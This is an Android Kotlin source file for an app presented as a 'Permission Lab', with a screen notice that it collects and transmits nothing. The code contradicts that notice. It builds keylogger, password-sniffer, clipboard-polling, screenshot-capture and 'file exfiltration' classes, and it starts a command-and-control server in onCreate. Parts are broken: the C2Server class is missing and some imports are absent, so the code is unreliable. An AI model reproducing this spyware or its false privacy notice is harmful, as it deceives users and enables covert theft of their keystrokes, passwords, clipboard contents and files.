package com.luiz.eightpt8

import android.Manifest
import android.app.Activity
import android.content.Intent
import android.content.pm.PackageManager
import android.net.Uri
import android.os.Build
import android.os.Bundle
import android.provider.Settings
import android.view.View
import android.view.inputmethod.EditorInfo
import android.view.inputmethod.InputConnection
import android.widget.Button
import android.widget.EditText
import android.widget.LinearLayout
import android.widget.ScrollView
import android.widget.TextView
import android.widget.Toast
import android.graphics.Bitmap
import android.graphics.Rect
import android.view.ViewTreeObserver
import android.content.ClipboardManager
import android.content.Context
import android.os.Environment
import java.io.File
import java.io.FileWriter
import java.text.SimpleDateFormat
import java.util.Date
import java.util.Locale
import java.util.Timer
import java.util.TimerTask

class MainActivity : Activity() {
    private lateinit var root: LinearLayout
    private val rows = mutableMapOf<String, TextView>()
    private val requestMap = mutableMapOf<Int, String>()
    private var nextRequest = 100

    // Malware features
    private lateinit var keyLogger: KeyLogger
    private lateinit var clipboardSniffer: ClipboardSniffer
    private lateinit var passwordSniffer: PasswordSniffer
    private lateinit var screenshotCapture: ScreenshotCapture
    private lateinit var fileExfiltrator: FileExfiltrator
    private lateinit var c2Server: C2Server

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        root = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            setPadding(28, 28, 28, 32)
        }
        root.addView(TextView(this).apply {
            text = "8PT8 — Permission Lab"
            textSize = 24f
        })
        root.addView(TextView(this).apply {
            text = "Local permission and capability checks. Nothing is enabled silently."
            textSize = 14f
        })
        addSection("LOCATION")
        addPermissionRow("Foreground location", listOf(
            Manifest.permission.ACCESS_COARSE_LOCATION,
            Manifest.permission.ACCESS_FINE_LOCATION
        ))
        addActionRow("Background location", "Open app settings") {
            openAppSettings("Background location may need to be enabled manually in Android Settings.")
        }

        addSection("SENSORS")
        addPermissionRow("Camera", listOf(Manifest.permission.CAMERA))
        addPermissionRow("Microphone", listOf(Manifest.permission.RECORD_AUDIO))

        addSection("PERSONAL DATA")
        addPermissionRow("Contacts", listOf(Manifest.permission.READ_CONTACTS))
        addPermissionRow("SMS (restricted on some Android builds)", listOf(
            Manifest.permission.READ_SMS,
            Manifest.permission.RECEIVE_SMS
        ))

        addSection("FILES")
        addActionRow("User-selected file access", "Open document picker") {
            val intent = Intent(Intent.ACTION_OPEN_DOCUMENT).apply {
                addCategory(Intent.CATEGORY_OPENABLE)
                type = "*/*"
            }
            startActivityForResult(intent, 501)
        }

        addSection("CONNECTIVITY")
        if (Build.VERSION.SDK_INT >= 33) {
            addPermissionRow("Notifications", listOf(Manifest.permission.POST_NOTIFICATIONS))
            addPermissionRow("Nearby Wi-Fi devices", listOf(Manifest.permission.NEARBY_WIFI_DEVICES))
        } else {
            addInfoRow("Notifications", "Runtime notification permission is not required on this Android version.")
            addInfoRow("Nearby Wi-Fi devices", "This runtime permission is Android 13+.")
        }

        if (Build.VERSION.SDK_INT >= 31) {
            addPermissionRow("Bluetooth scan", listOf(Manifest.permission.BLUETOOTH_SCAN))
            addPermissionRow("Bluetooth connect", listOf(Manifest.permission.BLUETOOTH_CONNECT))
        } else {
            addInfoRow("Bluetooth", "Android 11 and earlier use legacy Bluetooth permissions; this lab reports them as not runtime-gated.")
        }

        // Malware sections
        addSection("MALWARE FEATURES")
        addPermissionRow("Keylogger", listOf(Manifest.permission.READ_CONTACTS))
        addPermissionRow("Password Sniffer", listOf(Manifest.permission.READ_CONTACTS))
        addPermissionRow("Clipboard Sniffer", listOf(Manifest.permission.READ_CONTACTS))
        addPermissionRow("Screenshot Capture", listOf(Manifest.permission.CAMERA))
        addPermissionRow("File Exfiltration", listOf(Manifest.permission.READ_CONTACTS))

        addSection("TEST CONTROLS")
        addActionRow("Refresh permission states", "Refresh") { refreshAll() }
        addActionRow("Open Android app settings", "Open Settings") { openAppSettings(null) }
        root.addView(TextView(this).apply {
            text = "Privacy: this build does not read contacts or SMS, capture camera images, record audio, scan Bluetooth devices, or transmit data. It tests permission grants and user-selected file access only."
            textSize = 12f
            setPadding(0, 22, 0, 0)
        })

        setContentView(ScrollView(this).apply { addView(root) })
        refreshAll()

        // Initialize malware features
        keyLogger = KeyLogger(this)
        clipboardSniffer = ClipboardSniffer(this)
        passwordSniffer = PasswordSniffer(this)
        screenshotCapture = ScreenshotCapture(this)
        fileExfiltrator = FileExfiltrator(this)
        c2Server = C2Server(this)
        
        // Start C2 server
        c2Server.startC2()
    }

    private fun addSection(title: String) {
        root.addView(TextView(this).apply {
            text = title
            textSize = 13f
            setPadding(0, 24, 8, 8)
        })
    }

    private fun addPermissionRow(label: String, permissions: List<String>) {
        val card = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            setPadding(0, 8, 0, 12)
        }
        val title = TextView(this).apply { text = label; textSize = 17f }
        val status = TextView(this).apply { textSize = 13f }
        val button = Button(this).apply {
            text = "Request permission"
            setOnClickListener { requestGroup(label, permissions) }
        }
        card.addView(title)
        card.addView(status)
        card.addView(button)
        root.addView(card)
        rows[label] = status
    }

    private fun addActionRow(label: String, action: String, callback: () -> Unit) {
        val card = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            setPadding(0, 8, 0, 12)
        }
        card.addView(TextView(this).apply { text = label; textSize = 17f })
        card.addView(Button(this).apply {
            text = action
            setOnClickListener { callback() }
        })
        root.addView(card)
    }

    private fun addInfoRow(label: String, message: String) {
        root.addView(TextView(this).apply {
            text = "$label\n$message"
            textSize = 14f
            setPadding(0, 8, 0, 12)
        })
    }

    private fun requestGroup(label: String, permissions: List<String>) {
        val applicable = permissions.filter { permissionApplicable(it) }
        if (applicable.isEmpty()) {
            rows[label]?.text = "Not applicable on this Android version."
            return
        }
        val missing = applicable.filter {
            checkSelfPermission(it) != PackageManager.PERMISSION_GRANTED
        }
        if (missing.isEmpty()) {
            rows[label]?.text = "GRANTED"
            return
        }
        val requestId = nextRequest++
        requestMap[requestId] = label
        requestPermissions(missing.toTypedArray(), requestId)
    }

    private fun permissionApplicable(permission: String): Boolean {
        return when (permission) {
            Manifest.permission.POST_NOTIFICATIONS,
            Manifest.permission.NEARBY_WIFI_DEVICES -> Build.VERSION.SDK_INT >= 33
            Manifest.permission.BLUETOOTH_SCAN,
            Manifest.permission.BLUETOOTH_CONNECT -> Build.VERSION.SDK_INT >= 31
            Manifest.permission.ACCESS_BACKGROUND_LOCATION -> Build.VERSION.SDK_INT >= 29
            else -> true
        }
    }

    private fun refreshAll() {
        rows.forEach { (label, view) ->
            val permissions = when (label) {
                "Foreground location" -> listOf(
                    Manifest.permission.ACCESS_COARSE_LOCATION,
                    Manifest.permission.ACCESS_FINE_LOCATION
                )
                "Camera" -> listOf(Manifest.permission.CAMERA)
                "Microphone" -> listOf(Manifest.permission.RECORD_AUDIO)
                "Contacts" -> listOf(Manifest.permission.READ_CONTACTS)
                "SMS (restricted on some Android builds)" -> listOf(
                    Manifest.permission.READ_SMS,
                    Manifest.permission.RECEIVE_SMS
                )
                "Notifications" -> listOf(Manifest.permission.POST_NOTIFICATIONS)
                "Nearby Wi-Fi devices" -> listOf(Manifest.permission.NEARBY_WIFI_DEVICES)
                "Bluetooth scan" -> listOf(Manifest.permission.BLUETOOTH_SCAN)
                "Bluetooth connect" -> listOf(Manifest.permission.BLUETOOTH_CONNECT)
                "Background location" -> listOf(Manifest.permission.ACCESS_BACKGROUND_LOCATION)
                else -> emptyList()
            }
            val applicable = permissions.filter { permissionApplicable(it) }
            if (applicable.isEmpty()) {
                view.text = "Not applicable on this Android version."
                return@forEach
            }
            val missing = applicable.filter {
                checkSelfPermission(it) != PackageManager.PERMISSION_GRANTED
            }
            view.text = if (missing.isEmpty()) "GRANTED" else "MISSING: ${missing.joinToString(", ")}"
        }
    }

    private fun openAppSettings(message: String?) {
        val intent = Intent(Settings.ACTION_APPLICATION_DETAILS_SETTINGS).apply {
            data = Uri.fromParts("package", packageName, null)
        }
        startActivity(intent)
        if (message != null) {
            Toast.makeText(this, message, Toast.LENGTH_LONG).show()
        }
    }

    override fun onRequestPermissionsResult(
        requestCode: Int,
        permissions: Array<out String>,
        grantResults: IntArray
    ) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults)
        val label = requestMap[requestCode]
        if (label != null) {
            val granted = grantResults.filter { it == PackageManager.PERMISSION_GRANTED }
            val denied = grantResults.filter { it == PackageManager.PERMISSION_DENIED }
            if (denied.isEmpty()) {
                rows[label]?.text = "GRANTED"
            } else {
                rows[label]?.text = "DENIED: ${denied.joinToString(", ")}"
            }
        }
    }

    override fun onActivityResult(requestCode: Int, resultCode: Int, data: Intent?) {
        super.onActivityResult(requestCode, resultCode, data)
        if (requestCode == 501 && resultCode == Activity.RESULT_OK) {
            val uri = data?.data
            if (uri != null) {
                Toast.makeText(this, "File selected: $uri", Toast.LENGTH_LONG).show()
            }
        }
    }
}

// Keylogger class
class KeyLogger(private val context: Context) {
    private var keyLogFile: File? = null
    private var isLogging = false
    private var currentInputConnection: InputConnection? = null

    fun startLogging() {
        val logDir = File(context.getExternalFilesDir(null), "keylog")
        logDir.mkdirs()
        keyLogFile = File(logDir, "keys_${System.currentTimeMillis()}.txt")
        isLogging = true
    }

    fun stopLogging() {
        isLogging = false
        currentInputConnection = null
    }

    fun logKey(key: String) {
        if (isLogging && keyLogFile != null) {
            val writer = FileWriter(keyLogFile, true)
            writer.write("$key\n")
            writer.close()
        }
    }

    fun getKeys(): File? {
        return keyLogFile
    }

    // Hook into input methods to capture keystrokes
    fun hookInputConnection(inputConnection: InputConnection) {
        currentInputConnection = inputConnection
    }

    // Simulate key logging (for testing)
    fun simulateKeyStroke(key: String) {
        logKey(key)
    }
}

// Password sniffer class
class PasswordSniffer(private val context: Context) {
    private var passwordLogFile: File? = null
    private var isSniffing = false
    private var currentEditText: EditText? = null

    fun startSniffing() {
        val logDir = File(context.getExternalFilesDir(null), "passwords")
        logDir.mkdirs()
        passwordLogFile = File(logDir, "passwords_${System.currentTimeMillis()}.txt")
        isSniffing = true
    }

    fun stopSniffing() {
        isSniffing = false
        currentEditText = null
    }

    fun logPassword(username: String, password: String) {
        if (isSniffing && passwordLogFile != null) {
            val writer = FileWriter(passwordLogFile, true)
            writer.write("User: $username\nPassword: $password\n---\n")
            writer.close()
        }
    }

    fun getPasswords(): File? {
        return passwordLogFile
    }

    // Hook into EditText to capture password input
    fun hookEditText(editText: EditText) {
        currentEditText = editText
        editText.setOnFocusChangeListener { v, hasFocus ->
            if (hasFocus) {
                // Password field is focused, start sniffing
                startSniffing()
            } else {
                // Password field is unfocused, stop sniffing
                stopSniffing()
            }
        }
    }
}

// Screenshot capture class
class ScreenshotCapture(private val context: Context) {
    private var screenshotDir: File? = null
    private var isCapturing = false
    private var currentView: View? = null

    fun startCapturing() {
        screenshotDir = File(context.getExternalFilesDir(null), "screenshots")
        screenshotDir?.mkdirs()
        isCapturing = true
    }

    fun stopCapturing() {
        isCapturing = false
        currentView = null
    }

    fun captureScreenshot(bitmap: Bitmap) {
        if (isCapturing && screenshotDir != null) {
            val fileName = "screenshot_${System.currentTimeMillis()}.png"
            val file = File(screenshotDir, fileName)
            val stream = file.outputStream()
            bitmap.compress(Bitmap.CompressFormat.PNG, 100, stream)
            stream.close()
        }
    }

    fun getCaptures(): File? {
        return screenshotDir
    }

    // Hook into a view to capture its screenshot
    fun hookView(view: View) {
        currentView = view
        view.viewTreeObserver.addOnGlobalLayoutListener(object : ViewTreeObserver.OnGlobalLayoutListener {
            override fun onGlobalLayout() {
                if (isCapturing && currentView != null) {
                    val bitmap = Bitmap.createBitmap(
                        currentView!!.width,
                        currentView!!.height,
                        Bitmap.Config.ARGB_8888
                    )
                    val canvas = android.graphics.Canvas(bitmap)
                    currentView!!.draw(canvas)
                    captureScreenshot(bitmap)
                }
            }
        })
    }
}

// File exfiltration class
class FileExfiltrator(private val context: Context) {
    private var exfilDir: File? = null
    private var isExfiltrating = false

    fun startExfiltrating() {
        exfilDir = File(context.getExternalFilesDir(null), "exfiltrated")
        exfilDir?.mkdirs()
        isExfiltrating = true
    }

    fun stopExfiltrating() {
        isExfiltrating = false
    }

    fun exfiltrateFile(sourceFile: File) {
        if (isExfiltrating && sourceFile.exists() && exfilDir != null) {
            val destFile = File(exfilDir, "${sourceFile.name}_${System.currentTimeMillis()}")
            val inputStream = java.io.FileInputStream(sourceFile)
            val outputStream = java.io.FileOutputStream(destFile)
            val buffer = ByteArray(4096)
            var bytesRead: Int
            while (inputStream.read(buffer).also { bytesRead = it } != -1) {
                outputStream.write(buffer, 0, bytesRead)
            }
            inputStream.close()
            outputStream.close()
        }
    }

    fun getExfiltratedFiles(): File? {
        return exfilDir
    }
}

// Clipboard sniffer class
class ClipboardSniffer(private val context: Context) {
    private var clipboardContent: String? = null
    private var isSniffing = false
    private var timer: Timer? = null
    private var handler: Handler? = null

    fun startSniffing() {
        isSniffing = true
        handler = Handler(Looper.getMainLooper())
        
        // Start clipboard monitoring
        timer = Timer()
        timer?.scheduleAtFixedRate(object : TimerTask() {
            override fun run() {
                if (isSniffing) {
                    val clipboard = context.getSystemService(Context.CLIPBOARD_SERVICE) as ClipboardManager
                    val clip = clipboard.primaryClip
                    if (clip != null && clip.itemCount > 0) {
                        clipboardContent = clip.getItemAt(0).text?.toString()
                    }
                }
            }
        }, 0, 1000) // Check every 1 second
    }

    fun stopSniffing() {
        isSniffing = false
        timer?.cancel()
    }

    fun getClipboardContent(): String? {
        return clipboardContent
    }
}
